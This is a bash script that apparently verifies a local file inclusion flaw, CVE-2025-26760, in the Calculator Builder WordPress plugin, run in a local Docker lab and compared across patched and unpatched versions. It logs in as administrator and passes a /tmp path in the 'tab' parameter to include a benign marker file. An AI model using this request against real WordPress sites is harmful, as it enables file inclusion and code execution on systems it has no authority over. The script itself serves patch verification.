#!/usr/bin/env bash
# Verify CVE-2025-26760 (Local File Inclusion) in Calculator Builder.
#
# The lab Docker containers must be running (lab/docker-compose.yml).
# Run this once with the plugin at 1.6.2, then again at 1.6.3.
#
#   # swap in the vulnerable version:
#   docker exec docker-test-wordpress-1 rm -rf /var/www/html/wp-content/plugins/calculator-builder
#   docker cp ../../targets/calculator-builder-1.6.2/calculator-builder \
#       docker-test-wordpress-1:/var/www/html/wp-content/plugins/calculator-builder
#   ./verify-lfi.sh          # -> marker INCLUDED (vulnerable)
#
#   # swap in the patched version and repeat:
#   ... targets/calculator-builder-src/calculator-builder ...
#   ./verify-lfi.sh          # -> marker NOT included (patched)
#
set -u
WPCLI=docker-test-wpcli-1
WPWEB=docker-test-wordpress-1
SITE=http://localhost:8090
ADMIN_USER=admin
ADMIN_PASS='AdminPass123!'      # set with: wp user update admin --user_pass=...

echo "== plugin version =="
docker exec "$WPCLI" wp plugin get calculator-builder --field=version --path=/var/www/html --allow-root 2>/dev/null

echo "== create marker file inside the web container =="
docker exec "$WPWEB" sh -c 'echo "<?php echo \"CB-LFI-MARKER-INCLUDED\"; ?>" > /tmp/cb_lfi_marker.php'

echo "== log in as administrator =="
CJ=$(mktemp)
curl -s -c "$CJ" "$SITE/wp-login.php" >/dev/null
curl -s -b "$CJ" -c "$CJ" \
  --data-urlencode "log=$ADMIN_USER" --data-urlencode "pwd=$ADMIN_PASS" \
  --data "wp-submit=Log+In&testcookie=1&redirect_to=$SITE/wp-admin/" \
  "$SITE/wp-login.php" -o /dev/null -w "login http=%{http_code}\n"

echo "== LFI attempt:  admin.php?page=calchub&tab=/tmp/cb_lfi_marker =="
if curl -s -b "$CJ" "$SITE/wp-admin/admin.php?page=calchub&tab=/tmp/cb_lfi_marker" \
     | grep -q "CB-LFI-MARKER-INCLUDED"; then
  echo "[+] MARKER INCLUDED  -> LFI is exploitable (vulnerable, e.g. <= 1.6.2)"
else
  echo "[-] marker not included -> blocked (patched, e.g. 1.6.3)"
fi
rm -f "$CJ"
